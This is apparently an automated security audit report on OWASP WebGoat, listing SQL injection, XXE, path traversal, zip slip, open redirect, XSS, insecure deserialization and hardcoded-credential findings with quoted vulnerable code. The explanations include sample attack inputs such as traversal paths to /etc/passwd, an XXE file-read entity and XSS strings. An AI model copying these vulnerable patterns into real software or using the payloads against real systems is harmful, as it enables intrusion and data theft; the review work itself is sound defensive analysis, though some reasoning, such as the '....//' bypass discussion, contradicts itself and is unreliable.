- **Explanation**: The code uses a single iteration of SHA-256 to hash passwords. SHA-256 is a fast cryptographic hash function, making it highly susceptible to brute-force and rainbow table attacks. Modern password storage requires slow, memory-hard key derivation functions (KDFs) such as bcrypt, scrypt, or Argon2, which introduce significant computational cost to deter offline cracking. Additionally, the salt is described in the comments as "static & too predictable," which further weakens the security of the hash.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded Secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The code contains hardcoded strings that appear to be used as salts for password hashing. Hardcoding cryptographic parameters like salts in source code is a security weakness. If this code were used in a production environment (or if the "deliberately insecure" nature is overlooked in a training context that mimics production), an attacker who gains access to the source code or decompiles the application would know the exact salts used. This significantly weakens the security of the password hashing mechanism, making it easier to perform offline brute-force or rainbow table attacks against the stored password hashes. Even in a training context, this is a concrete example of insecure configuration and hardcoded secrets that should be flagged.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing Access Control on User Creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```java
    @PostMapping(
        path = {"access-control/users", "access-control/users-admin-fix"},
        consumes = "application/json",
        produces = "application/json")
    @ResponseBody
    public User addUser(@RequestBody User newUser) {
      try {
        userRepository.save(newUser);
        return newUser;
      } catch (Exception ex) {
        log.error("Error creating new User", ex);
        return null;
      }
```
- **Explanation**: The `addUser` endpoint allows any authenticated user (or potentially unauthenticated if security config is loose, but typically any logged-in user in WebGoat context) to create new users without verifying if the current user has administrative privileges. This allows an attacker to create arbitrary users, potentially with admin roles (if the `User` object allows setting `isAdmin`), leading to privilege escalation or account takeover. The path `access-control/users-admin-fix` implies this should be restricted, but the method lacks any authorization check (unlike `usersFixed` which checks `currentUser.isAdmin()`).

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
return new ModelAndView("redirect:" + url);
```
- **Explanation**: The `url` parameter is taken directly from user input and used to construct a redirect without any validation or sanitization. An attacker can craft a URL like `http://victim.com/OpenRedirect/realRedirect?url=https://evil.com` to trick users into clicking a link that appears to be from the trusted domain but actually redirects them to a malicious site. This can be used for phishing attacks, bypassing security controls, or launching further attacks.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [CRITICAL] Path Traversal in File Upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct a `File` object without sanitization. An attacker can provide a `fullName` containing path traversal sequences (e.g., `../../etc/passwd` or `../../../tmp/malicious.sh`). Although the code checks if the canonical path differs from the expected directory to determine if the challenge is "solved", it still proceeds to create the file and copy the content at the traversed location. This allows an attacker to write arbitrary files to the filesystem, potentially leading to Remote Code Execution (RCE) if they can overwrite application configuration files, deploy webshells, or modify system files.

### [HIGH] Path Traversal in File Read
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The `username` parameter is concatenated directly into the file path without validation. While `@CurrentUsername` suggests this comes from an authenticated session, if the username can be manipulated (e.g., via account creation or token manipulation) or if the authentication mechanism is weak, an attacker could use path traversal sequences in the username (e.g., `../../etc`) to list and read files outside the intended directory. The subsequent code reads the first file found, which could be sensitive data if the directory traversal succeeds.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insecure Path Traversal Sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The code attempts to sanitize the `fullName` parameter by removing the literal string `"../"`. This is a classic and ineffective defense against path traversal attacks. An attacker can bypass this filter by using alternative traversal sequences such as `"..\\\\"` (on Windows), `"....//"` (which becomes `"../"` after one removal if not handled iteratively, though simple replace is single-pass, so `"....//"` becomes `"../"` which is still dangerous if the underlying library doesn't normalize, or more simply, using URL-encoded characters if not decoded before this check, or using null bytes if the underlying system supports them). More critically, simply removing `"../"` does not prevent absolute paths (e.g., `/etc/passwd` or `C:\Windows\...`) or other relative traversal variants that might be interpreted by the file system or the `super.execute` method. If `super.execute` uses the `fullName` to construct a file path without further validation (like `Paths.get(baseDir, fullName).normalize()` and checking if it starts with `baseDir`), an attacker can write files to arbitrary locations on the server, leading to remote code execution or data destruction.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal in File Retrieval
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```java
      if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
        return ResponseEntity.badRequest()
            .body("Illegal characters are not allowed in the query params");
      }
      try {
        var id = request.getParameter("id");
        var catPicture =
            new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The code attempts to prevent path traversal by checking if the raw query string contains `..` or `/`. However, this check is bypassable. An attacker can use URL-encoded characters (e.g., `%2e%2e%2f` for `../`) or other encoding tricks that `request.getQueryString()` might not decode in a way that triggers the simple `contains` check, while `request.getParameter("id")` will decode them. Furthermore, even if the check catches `..`, it does not prevent access to files outside the directory if the OS allows other traversal methods or if the check is flawed. More critically, the logic allows reading any file ending in `.jpg` if the path traversal is successful. The `new File` constructor with a relative path containing `..` will resolve to a parent directory. For example, if the check is bypassed, `id=../../etc/passwd` (if it could be made to end in .jpg or if the extension check is bypassed) could be exploited. In this specific case, the extension is hardcoded to `.jpg`, but the directory traversal allows reading any `.jpg` file on the system, which is a significant information disclosure vulnerability. The reliance on a simple string check on the raw query string is a classic anti-pattern for path traversal prevention.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [CRITICAL] Zip Slip (Path Traversal in Zip Extraction)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The code extracts files from a user-supplied ZIP archive without validating the entry names. An attacker can craft a ZIP file with entries containing path traversal sequences (e.g., `../../etc/cron.d/malicious` or `../../../var/www/html/shell.php`). When `new File(tmpZipDirectory.toFile(), e.getName())` is resolved, the resulting path escapes the intended temporary directory. `Files.copy` then writes the attacker-controlled content to arbitrary locations on the file system, potentially leading to Remote Code Execution (RCE) if the application has write permissions to critical directories (like web roots, cron jobs, or SSH authorized_keys).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Insecure Obfuscation Used as Security Control
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327
- **Evidence**:
```java
    public static String encode(final String value) {
      if (value == null) {
        return null;
      }
  
      String encoded = value.toLowerCase() + SALT;
      encoded = revert(encoded);
      encoded = hexEncode(encoded);
      return base64Encode(encoded);
    }
```
- **Explanation**: The code uses a combination of lowercasing, string reversal, hex encoding, and Base64 encoding to "protect" data. This is a form of obfuscation, not encryption. It provides no confidentiality or integrity guarantees. An attacker can easily reverse the process (Base64 decode -> Hex decode -> Reverse -> Strip Salt) to recover the original data. If this class is used to protect sensitive information (like cookies, as suggested by the package name `spoofcookie`), it is vulnerable to trivial decryption. Additionally, the `SALT` is generated randomly at class load time (`RandomStringUtils.randomAlphabetic(10)`), meaning it is not persistent. If the application restarts, the salt changes, and previously encoded data cannot be decoded, or if the salt is somehow leaked (e.g., via memory dump or if the class is decompiled and the random seed is predictable), the "security" is completely broken. Proper encryption (e.g., AES) should be used instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `accountName` parameter, derived directly from user input (`@RequestParam`), is concatenated into a SQL query string without sanitization or parameterization. This allows an attacker to inject arbitrary SQL commands, potentially leading to data exfiltration, modification, or deletion. Although this is a training application (WebGoat) designed to demonstrate this vulnerability, the code itself contains a critical SQL injection flaw.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The `action` parameter is directly concatenated into the SQL query string without sanitization or parameterization. An attacker can manipulate the `action_string` request parameter to execute arbitrary SQL commands, potentially leading to data exfiltration, modification, or deletion. Although this is a training application (WebGoat) designed to demonstrate SQL injection, the code itself contains a critical vulnerability that would be exploitable in a production environment.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via String Concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` parameter, which is derived directly from user input (`@RequestParam String userid`), is concatenated directly into the SQL query string without sanitization or parameterization. Although a `PreparedStatement` is used, the injection occurs before the statement is prepared. An attacker can manipulate the `userid` parameter to execute arbitrary SQL commands, potentially leading to data exfiltration, modification, or deletion.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in `injectableQueryConfidentiality`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` parameters are directly concatenated into the SQL query string without sanitization or parameterization. An attacker can manipulate these inputs to execute arbitrary SQL commands, potentially bypassing authentication, extracting sensitive data, or modifying the database. Although this is a training exercise (WebGoat), the code pattern represents a critical vulnerability class.

### [CRITICAL] SQL Injection in `log` method
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137`
- **CWE**: CWE-89
- **Evidence**:
```java
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The `action` parameter (which contains the previously constructed vulnerable query) is concatenated into the `INSERT` statement. Since `action` originates from user input via the `name` and `auth_tan` parameters, this allows for a second-order SQL injection. An attacker can inject malicious SQL into the `access_log` table, potentially leading to data corruption or further exploitation if the log data is later processed in other SQL contexts.

### [MEDIUM] Cross-Site Scripting (XSS) via Exception Message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
```
- **Explanation**: The `e.getMessage()` from `SQLException` is directly inserted into the HTML output without escaping. If the database error message contains user-controlled input (which is likely given the SQL injection vulnerability), an attacker could inject malicious JavaScript code that executes in the victim's browser. This is a reflected XSS vulnerability.

### [MEDIUM] Cross-Site Scripting (XSS) via Exception Message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:95`
- **CWE**: CWE-79
- **Evidence**:
```java
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
```
- **Explanation**: Similar to the previous XSS vulnerability, the `e.getMessage()` from the generic `Exception` is directly inserted into the HTML output without escaping. This allows for potential XSS if the exception message contains user-controlled data.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      try (Connection connection = dataSource.getConnection()) {
        // V2019_09_26_7__employees.sql
        int oldMaxSalary = this.getMaxSalary(connection);
        int oldSumSalariesOfOtherEmployees = this.getSumSalariesOfOtherEmployees(connection);
        // begin transaction
        connection.setAutoCommit(false);
        // do injectable query
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` parameters are directly concatenated into the SQL query string without any sanitization or parameterization. Although this is a training application (WebGoat) designed to demonstrate SQL injection, the code itself contains a critical vulnerability. An attacker can manipulate the `name` or `auth_tan` input to execute arbitrary SQL commands, potentially leading to data exfiltration, modification, or deletion. The use of `Statement` instead of `PreparedStatement` exacerbates this issue.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure Deserialization via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The application uses XStream to deserialize user-controlled input (`payload`) without proper security restrictions. Although `xstream.setClassLoader` is used, it does not prevent deserialization of arbitrary classes that might be present in the classloader or allow for gadget chains if the classloader is broad. More critically, XStream is known to be vulnerable to deserialization attacks if not properly configured with a whitelist of allowed types. The code attempts to mitigate this by checking `instanceof ContactImpl` later, but the deserialization itself (`fromXML`) happens first, which can trigger malicious code execution during the deserialization process (e.g., via `readObject` or similar hooks in gadget classes). An attacker can craft a malicious XML payload that instantiates a dangerous class (like `Runtime` or other RCE gadgets) leading to Remote Code Execution.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
      if (XSS_PATTERN.test(field1)) {
        userSessionData.setValue("xss-reflected-5a-complete", "true");
        if (field1.toLowerCase().contains("console.log")) {
          return success(this)
              .feedback("xss-reflected-5a-success-console")
              .output(cart.toString())
              .build();
```
- **Explanation**: The `field1` parameter is taken directly from user input and appended to the `cart` StringBuilder without any sanitization or encoding. The resulting string is then returned as the response body via `.output(cart.toString())`. Although this is a training application (WebGoat) designed to demonstrate XSS vulnerabilities, the code itself contains a classic reflected XSS vulnerability. If this code were deployed in a production environment without proper output encoding, an attacker could inject malicious JavaScript into the `field1` parameter, which would be executed in the victim's browser.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path Traversal via Unsanitized Username
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
```
- **Explanation**: The code constructs a file path using `user.getUsername()` without sanitization. If the username contains path traversal characters (e.g., `../../`), an attacker could write the `secret.txt` file to arbitrary locations on the filesystem, potentially overwriting critical system files or application configuration files. While WebGoat usernames are typically controlled, relying on unsanitized user input for file paths is a security weakness.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71`
- **CWE**: CWE-611
- **Evidence**:
```java
      var xif = XMLInputFactory.newInstance();
      
      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }
      
      var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The `parseXml` method creates an `XMLInputFactory` instance. While it sets `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to empty strings when `securityEnabled` is true, it fails to disable external general entities or external parameter entities. In many Java XML implementations (and specifically in the context of WebGoat which is designed to demonstrate this vulnerability), simply setting these two properties is often insufficient to prevent XXE if the underlying parser still allows external entity resolution via other mechanisms or if the `securityEnabled` flag is false (which is likely the case in the vulnerable lesson scenario). An attacker can supply a malicious XML payload containing an external entity definition (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files, perform SSRF, or cause Denial of Service. The comment "TODO fix me disabled for now" further suggests that the security controls are not fully implemented or are intentionally bypassed for the lesson, leaving the code vulnerable to XXE attacks when parsing untrusted XML input.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [CRITICAL] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The application accepts user-controlled XML input (`commentStr`) and parses it using `comments.parseXml`. The second argument `false` likely indicates that external entities are not disabled (or that secure processing is off), allowing an attacker to craft a malicious XML payload containing an External Entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`). This allows the attacker to read sensitive files from the server's filesystem, perform Server-Side Request Forgery (SSRF), or cause Denial of Service (DoS) via entity expansion. Although this is a WebGoat lesson designed to teach XXE, the code itself implements the vulnerable pattern without mitigation (such as disabling DTDs or external entities in the XML parser configuration).

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [CRITICAL] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The `createNewComment` method accepts raw user input (`commentStr`) and passes it to `comments.parseXml` with the second argument set to `false`. In the context of WebGoat (a security training platform), this parameter typically controls whether external entities are disabled. Setting it to `false` implies that external entity processing is enabled or not explicitly disabled. This allows an attacker to craft a malicious XML payload containing an External Entity (XXE) declaration. By referencing local file paths (e.g., `file:///etc/passwd` or `file:///C:/Windows/...`), the attacker can read sensitive files from the server's filesystem. The `checkSolution` method further confirms this intent by checking if the parsed comment text contains specific directory names, indicating that the lesson is designed to demonstrate successful file disclosure via XXE.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in File Upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The code uses `multipartFile.getOriginalFilename()` directly to resolve the file path without sanitizing it. An attacker can provide a filename containing path traversal sequences (e.g., `../../etc/passwd` or `../../../windows/system32/config/sam`) to write files outside the intended `destinationDir`. This allows arbitrary file write, which can lead to remote code execution (e.g., overwriting application configuration or web shell files) or denial of service.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Path Traversal in File Server
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The application exposes a file server endpoint at `/files/**` mapped to a local directory. While Spring's `ResourceHttpRequestHandler` typically sanitizes path traversal attempts (like `../`) by normalizing the path and rejecting those that escape the root, relying solely on this default behavior without explicit validation or a secure base path configuration is risky. If the `fileLocation` property is misconfigured or if there are specific Spring versions with known bypasses, an attacker could potentially read arbitrary files on the server. More critically, if the `fileLocation` is not strictly controlled to a safe, isolated directory, the exposure of the entire directory structure (including potentially sensitive files if they are placed there) is a security weakness. However, the most direct vulnerability here is the lack of explicit protection against path traversal if the underlying Spring version or configuration allows it, or if the `fileLocation` itself is manipulated. Given the context of WebGoat (a security training tool), this is likely an intentional vulnerability for demonstration, but in a production context, it represents a potential path traversal risk if not properly mitigated by the framework's defaults.

Note: In many modern Spring Boot versions, the default `ResourceHttpRequestHandler` does prevent path traversal. However, the configuration does not explicitly restrict the file types or enforce a secure base path, which is a best practice. If the `fileLocation` is user-influenced or not strictly validated, this becomes a high-severity issue. Assuming standard Spring behavior, this is a medium-severity configuration weakness due to the broad exposure of the file system directory.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [CRITICAL] Plaintext Password Storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```java
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: The application configures Spring Security to use `NoOpPasswordEncoder`, which performs no hashing or encoding on passwords. This implies that user passwords are stored in the database in plaintext. If the database is compromised (e.g., via SQL injection or backup theft), all user credentials are immediately exposed. This is a critical failure of the authentication mechanism.

### [HIGH] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Cross-Site Request Forgery (CSRF) protection is explicitly disabled. Since the application uses cookie-based session management (implied by `invalidateHttpSession` and standard Spring Security form login), an attacker can craft malicious requests that are automatically sent with the victim's session cookies. This allows the attacker to perform actions on behalf of the authenticated user, such as changing passwords, uploading files, or modifying data, without the user's knowledge or consent.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The configuration provides a default value of `password` for the SSL keystore password if the environment variable `WEBGOAT_KEYSTORE_PASSWORD` is not set. If an attacker gains access to the keystore file (e.g., via a path traversal vulnerability or file disclosure), they can decrypt the private key using this weak, publicly known default password, compromising the integrity of the TLS connection and potentially allowing man-in-the-middle attacks or impersonation.

### [MEDIUM] Sensitive information disclosure via stack traces
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting `include-stacktrace` to `always` causes the application to return full Java stack traces in error responses sent to the client. This exposes internal implementation details, such as class names, method names, library versions, and file paths, which can be leveraged by an attacker to identify specific vulnerabilities in the application or its dependencies.

### [MEDIUM] Sensitive information disclosure via Actuator endpoints
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The Actuator `health` endpoint is configured to show details (`show-details=always`), and the `env` and `configprops` endpoints are exposed. If the application is not properly secured (e.g., missing authentication on these endpoints or exposed to the public internet), this configuration allows an attacker to retrieve environment variables, configuration properties, and detailed health status. This can leak sensitive information such as database connection strings, API keys, or internal service statuses.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded Credentials
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The code contains a hardcoded password string `"bm5nhSkxCXZkKRy4"` used for authentication. Since this is client-side JavaScript, the source code is fully visible to any user. An attacker can inspect the page source or network traffic to retrieve this credential and use it to authenticate as the user 'Jerry' (or potentially other users if the password is reused), leading to unauthorized access.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based Cross-Site Scripting (XSS) via unescaped HTML injection
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```javascript
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `render` function takes the `content` attribute from the Backbone model and injects it directly into the DOM using jQuery's `.html()` method. If the `content` string is derived from user input, URL parameters, or any untrusted source (such as a compromised API response or a maliciously crafted lesson definition), an attacker can inject arbitrary JavaScript. For example, if `content` contains `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>`, it will execute in the context of the user's browser. This allows for session hijacking, credential theft, or defacement of the application.

### [MEDIUM] DOM-based Cross-Site Scripting (XSS) via unescaped server response
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```javascript
this.$curFeedback.html(polyglot.t(s) || "");
```
- **Explanation**: The `renderFeedback` function takes the `feedback` string from the server response (`data.feedback`), processes it with `removeSlashesFromJSON`, and then injects it into the DOM using `.html()`. While `polyglot.t` is a translation function, it typically does not sanitize HTML unless specifically configured to do so (and even then, it's often intended for static strings). If the server-side application reflects user input in the `feedback` field without proper HTML encoding, an attacker can inject malicious scripts. For instance, if a user submits a payload in a form field that is reflected back in the `feedback` JSON response, it will be executed as HTML/JS in the browser.

### [MEDIUM] DOM-based Cross-Site Scripting (XSS) via unescaped server response
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```javascript
this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: Similar to `renderFeedback`, the `renderOutput` function injects the `output` string from the server response into the DOM using `.html()`. If the `output` field contains user-controlled data that is not properly sanitized on the server side, it can lead to XSS. This is a common vulnerability in applications that display user-generated content or error messages directly in the UI without escaping.
